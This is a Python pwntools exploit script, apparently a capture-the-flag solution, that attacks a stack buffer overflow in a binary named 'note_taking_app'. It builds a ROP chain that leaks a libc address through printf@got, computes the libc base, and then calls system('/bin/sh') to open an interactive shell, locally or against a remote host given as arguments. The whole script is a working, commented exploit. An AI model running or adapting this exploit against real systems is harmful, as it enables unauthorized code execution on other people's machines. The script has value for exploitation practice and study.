#!/usr/bin/env python3
from pwn import *
from sys import argv

binary = ELF('note_taking_app', checksec=False)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

s = lambda x, r="": \
  p.sendafter(r, x) if r else p.send(x)
sl = lambda x, r="": \
  p.sendlineafter(r, x) if r else p.sendline(x)
log_addr = lambda name, addr: \
  log.info("%s: %#lx"%(name, addr))


REMOTE = len(argv) >= 4 and argv[1] == '-r'
def start():
  if REMOTE:
    return remote(argv[2], int(argv[3]))
  return binary.process(env={})

# sub_401196: scanf("%s", buf) at rbp-0xd0, no canary, stripped binary
offset      = 216
pop_rdi     = 0x401613   # pop rdi ; ret
ret         = 0x40101a   # ret
printf_plt  = binary.plt['printf']
printf_got  = binary.got['printf']   # puts@got (0x404020) has a space in its address
main        = 0x401386

# scanf("%s") stops at whitespace, so no payload byte may be one

# Quirk: before the epilogue, sub_401196 copies its buffer over main's v16
# array, which is exactly where rsp lands after the overwritten return
# address. The chain is therefore split: the first gadget goes in the
# return slot (offset 216), the following qwords are read back from
# offset 0 of the same input.
def build(first, rest):
  payload  = b''.join(map(p64, rest)).ljust(184, b'A')  # chain continuation
  payload += b'B'*4                                     # v17
  payload += b'C'*12                                    # padding
  payload += b'D'*8                                     # saved rbx
  payload += b'E'*8                                     # saved rbp
  payload += p64(first)                                 # return address
  return payload

has_ws = lambda payload: \
           any(c in payload for c in b'\x09\x0a\x0b\x0c\x0d\x20')


p = start()
for i in range(0,50):
  # stage 1: printf(printf@got), then back to main
  payload = build(pop_rdi, [printf_got, ret, printf_plt, ret, main])
  if has_ws(payload):
    raise RuntimeError('stage-1 payload has whitespace')
  sl(b'1', b'Enter Choice Below\n')
  sl(payload, b'Enter Note Below\n')

  leak = u64(p.recvline().strip().ljust(8, b'\x00'))
  # printf stops at a NUL byte inside the address: too-short leak is useless
  if leak < 0x100000000000:
    log.warning('truncated leak %#lx, retrying', leak)
    continue
  log_addr('printf leak', leak)
  libc.address = leak - libc.sym['printf']
  log_addr('libc base', libc.address)

  # stage 2: system("/bin/sh")
  binsh = next(libc.search(b'/bin/sh'))
  payload = build(pop_rdi, [binsh, ret, libc.sym['system']])
  
  if has_ws(payload):
    log.warning('whitespace byte in stage-2 payload (bad ASLR), retrying')
    continue

  # the menu prompt was already consumed: send the choice directly
  p.sendline(b'1')
  sl(payload, b'Enter Note Below\n')
  break
else:
  log.failure('no luck after 50 attempts')
  exit(1)

p.interactive()
